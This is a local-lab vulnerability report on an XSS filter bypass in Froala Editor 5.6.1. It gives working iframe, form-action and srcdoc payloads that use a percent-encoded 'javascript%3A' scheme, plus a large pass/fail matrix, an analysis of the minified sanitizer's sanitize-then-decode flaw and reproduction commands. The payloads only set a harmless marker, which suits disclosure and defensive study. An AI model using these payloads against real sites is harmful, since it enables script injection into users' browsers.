# Froala Editor 5.6.1 — reproducible `iframe src` javascript: bypass (local lab)

**Verdict: YES — a reproducible bypass exists in 5.6.1.**
The original 5.6.0 payload is blocked by 5.6.1's new IFRAME/EMBED post-filter, but
pre-percent-encoding the colon (`javascript%3A//…`) evades the filter and is then
decoded back to `javascript://…` by Froala's own `%3A// → ://` normalization in
`html.set()`. The decoded URL is assigned with `innerHTML` and executes.

All execution evidence is a benign `window.__poc === 1` marker. No cookies, storage,
tokens, network callbacks, or exfiltration are used. The Playwright driver aborts
every request that is not `http://127.0.0.1:4181` or a non-network scheme, and the
key bypasses still execute (see `results-offline.json`). The only external request
observed at all is Froala's own telemetry to `https://c0.froala.com/i?u`, which the
driver aborts; the payload makes no request.

---

## 1. Minimal working payloads

Primary (works in `pkgd` and `core`, DOMPurify **off/global/explicit**, and offline):

```html
<iframe src="javascript%3A//%0atop.__poc=1">
```

Equivalent separators that also execute (each requires a JS line break after `//`
so the comment ends before the assignment):

```html
<iframe src="javascript%3A//%0dtop.__poc=1">
<iframe src="javascript%3A//%E2%80%A8top.__poc=1">   <!-- U+2028 -->
<iframe src="javascript%3A//%E2%80%A9top.__poc=1">   <!-- U+2029 -->
<iframe src="javascript%3A///%0atop.__poc=1">        <!-- triple slash -->
<iframe src="\tjavascript%3A//%0atop.__poc=1">       <!-- leading tab is stripped by sanitizeURL -->
```

Scheme case is irrelevant (`JAVASCRIPT%3A//…`, `JaVaScRiPt%3A//…` also work).
The `%3A` hex **must be uppercase** because the `html.set` replacement is
case-sensitive (`/%3A\/\//g`).

Second confirmed sink (only in `set`-style flows, not `insert`):

```html
<form action="javascript%3A//%0atop.__poc=1"><button type="submit">go</button></form>
```

(`form.submit()` executes the javascript URL; confirmed with DOMPurify off and global.)

Third confirmed sink (only when DOMPurify is **absent/off**):

```html
<iframe srcdoc="<iframe src='javascript%3A//%0atop.__poc=1'>">
```

With DOMPurify loaded, DOMPurify removes the `srcdoc` attribute entirely, so this
vector does not work in the `dp=global`/`dp=explicit` states.

---

## 2. Pass/fail matrix (condensed)

`before` = `window.__poc` observed immediately before the Froala sink ran;
`after` = `window.__poc` after a 900 ms wait. `after=1` is a real bypass.

| ID | Entry | Build | DOMPurify | before | after | iframe src after | Result |
|---|---|---|---|---|---|---|---|
| raw-control | raw innerHTML | – | – | null | 1 | `javascript://%0aparent.__poc=1` | control PASS |
| pkgd-none-set (original payload) | set | pkgd | none | null | null | (src removed) | BLOCKED |
| pkgd-global-set (original payload) | set | pkgd | global | null | null | (src removed) | BLOCKED |
| pkgd-explicit-set (original payload) | set | pkgd | explicit | null | null | (src removed) | BLOCKED |
| core-none-set (original payload) | set | core | none | null | null | (src removed) | BLOCKED |
| core-global-set (original payload) | set | core | global | null | null | (src removed) | BLOCKED |
| iframe-enc-colon-pkgd-none | set | pkgd | none | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| iframe-enc-colon-pkgd-global | set | pkgd | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| iframe-enc-colon-pkgd-explicit | set | pkgd | explicit | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| iframe-enc-colon-core-none | set | core | none | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| iframe-enc-colon-core-global | set | core | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| B-iframe-core-explicit | set | core | explicit | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| M-iframe-min-noClose | set | pkgd | global | null | **1** | `javascript://%0atop.__poc=1` | **BYPASS** |
| OFL-iframe-pkgd-global (offline) | set | pkgd | global | null | **1** | `javascript://%0atop.__poc=1` | **BYPASS** |
| OFL-iframe-core-none (offline) | set | core | none | null | **1** | `javascript://%0atop.__poc=1` | **BYPASS** |
| iframe-enc-colon-lower (`%3a`) | set | pkgd | global | null | null | `javascript%3a//…` | BLOCKED |
| iframe-enc-colon-mixedcase | set | pkgd | global | null | **1** | `JaVaScRiPt://…` | **BYPASS** |
| A-iframe-jS-0d | set | pkgd | global | null | **1** | `javascript://%0dparent.__poc=1` | **BYPASS** |
| A-iframe-jS-2028 | set | pkgd | global | null | **1** | `javascript://%E2%80%A8parent.__poc=1` | **BYPASS** |
| A-iframe-jS-2029 | set | pkgd | global | null | **1** | `javascript://%E2%80%A9parent.__poc=1` | **BYPASS** |
| A-iframe-leading-tab | set | pkgd | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| A-iframe-jS-09 (tab after //) | set | pkgd | global | null | null | `javascript://parent.__poc=1` | BLOCKED |
| A-iframe-jS-20 (space after //) | set | pkgd | global | null | null | `javascript://%20parent.__poc=1` | BLOCKED |
| A-iframe-jS-no-sep | set | pkgd | global | null | null | `javascript://parent.__poc=1` | BLOCKED |
| A-iframe-0A-upper | set | pkgd | global | null | null | `javascript://parent.__poc=1` | BLOCKED |
| A-iframe-0D-upper | set | pkgd | global | null | null | `javascript://parent.__poc=1` | BLOCKED |
| A-iframe-entity-colon | set | pkgd | global | null | null | (src removed) | BLOCKED |
| A-iframe-double-entity | set | pkgd | global | null | null | `javascript&#58;//…` | BLOCKED |
| A-iframe-double-colon | set | pkgd | global | null | null | `javascript%253A//…` | BLOCKED |
| A-iframe-double-pct | set | pkgd | global | null | null | `javascript://%250a…` | BLOCKED |
| A-iframe-enc-slashes | set | pkgd | global | null | null | `javascript%3A%2F%2F…` | BLOCKED |
| A-iframe-enc-j | set | pkgd | global | null | null | `%6Aavascript://…` | BLOCKED |
| iframe-enc-colon-insert | insert | pkgd | global | null | null | `javascript%3A//…` | BLOCKED (no `%3A//` decode on insert) |
| N-codeview-plain | codeview | pkgd | global | null | null | (src removed) | BLOCKED |
| N-codeview-enc | codeview | pkgd | global | null | **1** | `javascript://%0atop.__poc=1` | **BYPASS** |
| N-codeview-enc-none | codeview | pkgd | none | null | **1** | `javascript://%0atop.__poc=1` | **BYPASS** |
| case-pkgd-global-textarea | textarea init | pkgd | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| iframe-enc-colon-init-div | div init | pkgd | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| case-pkgd-global-div | div preloaded | pkgd | global | null | **1** | `javascript://%0aparent.__poc=1` | **BYPASS** |
| form-action-enc-colon-pkgd-none | form submit | pkgd | none | null | **1** | (form action `javascript://…`) | **BYPASS** |
| form-action-enc-colon-pkgd-global | form submit | pkgd | global | null | **1** | (form action `javascript://…`) | **BYPASS** |
| D-raw-form-plain | raw form | – | – | null | **1** | – | control PASS |
| formaction-enc-colon | form submit | pkgd | global | null | null | (element removed) | BLOCKED |
| anchor-enc-colon (in editor) | anchor click | pkgd | global | null | null | href `javascript://…` present | BLOCKED (contenteditable does not navigate) |
| C-raw-anchor-plain | raw click | – | – | null | **1** | – | control PASS (sink exists outside editor) |
| object-data-enc-colon | set | pkgd | global | null | null | object `data=javascript://…` present | BLOCKED (Chrome does not execute) |
| embed-src-enc-colon | set | pkgd | global | null | null | embed `src=javascript://…` present | BLOCKED (Chrome does not execute) |
| E-srcdoc-top | set | pkgd | none | null | **1** | srcdoc nested iframe ran | **BYPASS (no DP)** |
| O-srcdoc-min (dp global) | set | pkgd | global | null | null | srcdoc removed | BLOCKED |
| srcdoc-script | set | pkgd | none | null | null | script stripped | BLOCKED |

Full per-case records (exact payload, URL, entry, build, DOMPurify state,
markerBefore/After, iframe src, link href, html.get, blocked requests) are in
`matrix-5.6.1.json` (123 records).

---

## 3. Why the 5.6.1 guard fails (exact logic)

Source: `package/js/froala_editor.min.js` (stock npm 5.6.1). See
`source-excerpt.txt` for the exact excerpts and character offsets.

### 3.1 The new literal-only guard

```js
// helpers.hasScriptScheme (minified `c`), char ~35768
function c(e){
  return "string" == typeof e &&
    /^(?:javascript|vbscript):/i.test(
      e.replace(/[\s\u0000-\u001f\u007f-\u009f]/g, "")
    );
}
```

It strips ASCII whitespace/C0 controls, then requires a **literal** `javascript:`
or `vbscript:`. On `javascript%3A//…` the colon is percent-encoded, so it returns
`false`.

### 3.2 IFRAME/EMBED post-filter runs first, on the raw attribute

```js
// clean.html internals, char ~22562
M = ["data","poster","background","ping"], A = ["EMBED","IFRAME"], ...
function x(e,t){
  e = e.replace(/[\u0000-\u0020\u007f-\u009f]/g,"").toLowerCase();
  return /^(javascript|vbscript):/.test(e) ||
         (/^data:/.test(e) && !(t ? n : /^data:image\/(?!svg)/).test(e));
}
...
// char ~23570, runs BEFORE sanitizeURL on the same attribute
0 <= A.indexOf(n.tagName) && ["src","data-fr-src"].forEach(function(e){
  var t = n.getAttribute(e);
  t && x(T(t), true) && n.removeAttribute(e);   // T() = textContent, no %-decoding
});
...
n.getAttribute("src") && n.setAttribute("src", w.helpers.sanitizeURL(T(n.getAttribute("src"))));
```

The filter sees `javascript%3A//…`, so `x()` is false and the `src` survives.
Only *afterwards* is `sanitizeURL` applied.

### 3.3 `sanitizeURL` preserves the encoded colon

`sanitizeURL` (char ~38350) does, for a non-allow-listed scheme:

```js
n = c(e);                                  // hasScriptScheme: false for javascript%3A//
e = encodeURIComponent(e)
  .replace(/%2F/g, "/")
  .replace(/%25/g, "%")                    // pre-existing %3A is preserved
  ...
  .replace(/%3A(\d)/gi, (m,t) => n ? m : ":" + t)  // uppercase %3A before // untouched
  ...
  .replace(/%[0-1]+[0-9]+|%[0-1]+[A-F]+/g, "");     // does not touch %3A
```

Result: `sanitizeURL("javascript%3A//%0aparent.__poc=1")` returns the **same**
`javascript%3A//%0aparent.__poc=1`. (Confirmed in-browser via
`editor.helpers.sanitizeURL` — see `H-helpers-*` in `matrix-5.6.1.json`.)

### 3.4 DOMPurify sees the already-encoded URL

`clean.html` then runs the full-HTML DOMPurify pass (char ~29010) with
`ALLOW_UNKNOWN_PROTOCOLS: true`. Because the attribute value is already
`javascript%3A//…` (not `javascript:`), DOMPurify does not treat it as a script
URL and leaves it in place. (Observed `sanitizeCalls` show DOMPurify receives the
empty/encoded iframe, not a `javascript:` URL.)

### 3.5 `html.set` mutates the validated string after validation

```js
// html.set (minified `t`), char ~166997 / 167188
e = w.clean.html((e||"").trim(), [],[], w.opts.fullPage);   // sanitize FIRST
...
t = new RegExp("%3A//","g");
t = e.replace(t, "://");                                     // then decode %3A// -> ://
...
v(w.$el, t);   // v(): w.opts.htmlExecuteScripts ? e.html(t) : e.get(0).innerHTML = t
```

So the sequence is: **validate encoded string → mutate it into a dangerous URL →
assign via `innerHTML`**. This is a classic sanitize-then-mutate (TOCTOU) ordering
bug. The guard never re-checks the final string.

The `%3A//` replacement is also **case-sensitive**, which explains the negative
cases: lowercase `%3a//` is not restored, `%3A%2F%2F` is not restored (slashes
encoded), and uppercase `%0A`/`%0D` are deleted by `sanitizeURL`'s final cleanup
regex while lowercase `%0a`/`%0d` survive (so the newline must be lowercase hex).
The leading-tab case works because `%09` is all digits and is removed by that same
cleanup regex, leaving a clean `javascript%3A//…`.

### 3.6 Direct in-browser confirmation of the helper gap

Captured from the real 5.6.1 `editor.helpers` (not a reimplementation):

```
hasScriptScheme("javascript://%0aparent.__poc=1")      -> true
hasScriptScheme("javascript%3A//%0aparent.__poc=1")    -> false
sanitizeURL("javascript://%0aparent.__poc=1")          -> "javascript%3A//%0aparent.__poc=1"
sanitizeURL("javascript%3A//%0aparent.__poc=1")        -> "javascript%3A//%0aparent.__poc=1"
sanitizeURL("https://example.com/a")                   -> "https://example.com/a"
```

---

## 4. Strongest negative evidence (things that do NOT bypass)

- The **original** 5.6.0 payload `javascript://%0a…` is dead in 5.6.1 in every
  tested build/DP state: the IFRAME/EMBED post-filter removes the `src`, leaving
  `<iframe></iframe>` (`html.get()` shows `<p><iframe></iframe></p>`).
- `html.insert()` does **not** apply the `%3A// → ://` replacement, so the encoded
  payload stays `javascript%3A//…`, resolves as a relative URL, and does not run.
- Lowercase `%3a//` is not restored (case-sensitive replacement) → blocked.
- Double-encoded colon (`%253A`), encoded slashes (`%3A%2F%2F`), encoded scheme
  letter (`%6Aavascript`), and `%250a` all fail.
- HTML-entity colons (`&#58;`, `&colon;`, `&amp;#58;`) fail: the parser/`T()`
  exposes a literal `javascript:` to the post-filter (single entity), or the
  encoded form is never restored to `://` (double entity).
- Uppercase `%0A`/`%0D` and `&Newline;` fail (the newline is deleted, so `//…`
  remains a comment).
- Tab/space immediately after `//` fail (the assignment stays inside the `//`
  comment; a line terminator is required).
- `data-fr-src`-only iframes do not load.
- `button[formaction]` is stripped by the cleaner in this flow.
- `object[data]` and `embed[src]` keep `javascript://…` in the DOM but Chrome does
  not execute javascript: URLs there.
- `iframe[srcdoc]` nested payload is removed when DOMPurify is loaded; it works
  only with DOMPurify absent/off.
- `a[href]` inside the editor keeps `javascript://…` in `html.get()`, but clicking
  it inside `contenteditable` does not navigate (Froala/Chrome suppress link
  activation there). A raw, non-editor anchor with the same URL **does** execute
  (`C-raw-anchor-plain`), so the sink exists but is not reachable via the editor
  anchor click in this harness.
- The existing `/case.html` `entry=codeview` path is a harness artefact: it writes
  to `.fr-code-view` (the wrapper div) rather than `textarea.fr-code`, so its
  codeview cases report blocked. The corrected research harness
  (`research-561/harness.html`, which uses `textarea.fr-code`) confirms codeview
  **is** exploitable with the encoded payload. `/case.html` was not modified.

---

## 5. Environment and exact commands

- Server: `http://127.0.0.1:4181` (already running; PID from `server.pid`; never
  restarted or edited).
- Browser: system Chrome via Playwright 1.65.1 from the npx cache
  (`.../node_modules/playwright`), `headless: true`, local-only request routing
  (non-127.0.0.1 requests aborted).
- Assets copied (read-only source):
  `out/froala-5.6.1/package/css/*.min.css` and `js/*.min.js` →
  `lab/assets/froala-5.6.1/{css,js}/` preserving structure, so `/case.html`
  works with `ver=5.6.1&build=pkgd|core`.

Run the key evidence (from `lab/`):

```powershell
node research-561\run.cjs research-561\cases-smoke.json    research-561\results-smoke.json
node research-561\run.cjs research-561\cases-bypass1.json  research-561\results-bypass1.json
node research-561\run.cjs research-561\cases-bypass2.json  research-561\results-bypass2.json
node research-561\run.cjs research-561\cases-bypass3.json  research-561\results-bypass3.json
node research-561\run.cjs research-561\cases-case.json     research-561\results-case.json
node research-561\run.cjs research-561\cases-offline.json  research-561\results-offline.json
node research-561\run.cjs research-561\cases-poc.json      research-561\results-poc.json
node research-561\consolidate.cjs
node research-561\analyze-transform.cjs
node research-561\source-excerpts.cjs ..\..\out\froala-5.6.1\package\js\froala_editor.min.js research-561\source-excerpt.txt
```

Manual reproduction in a browser (local only):
`http://127.0.0.1:4181/research-561/poc-561.html?dp=off` and `?dp=on`.
Both show `window.__poc = 1` and `iframe src = javascript://%0atop.__poc=1`.

Existing harness with the copied assets:
`http://127.0.0.1:4181/case.html?ver=5.6.1&build=pkgd&dp=global&entry=set&payload=<iframe src="javascript%3A//%0aparent.__poc=1"></iframe>`
(url-encoded) reports `marker: 1`; the original `javascript://…` reports `marker: null`.

---

## 6. Evidence files (all under `lab/research-561/`)

| File | Contents |
|---|---|
| `harness.html` | Research harness: entry set/insert/codeview/textarea/div/anchor/form/raw/helpers. |
| `poc-561.html` | Minimal standalone PoC (dp on/off). |
| `run.cjs` | Playwright driver; blocks all non-local requests. |
| `cases-*.json` | Case definitions (smoke, bypass1/2/3, case.html, offline, poc). |
| `results-*.json` | Raw per-case JSON including page errors and blocked requests. |
| `matrix-5.6.1.json` | Normalized 123-record matrix (payload, URL, entry, build, DP, before/after, iframe src, link href, html.get). |
| `analyze-transform.cjs` | Reimplementation of the 5.6.1 helpers, annotated with source offsets, showing intermediate strings. |
| `source-excerpt.txt` | Exact minified source excerpts with character offsets. |
| `_extract.cjs` | Small source-extraction helper. |

No changes were made to `server.mjs`, `/case.html`, `/extra.html`, `/matrix.html`,
the public site, the report, or the npm package.
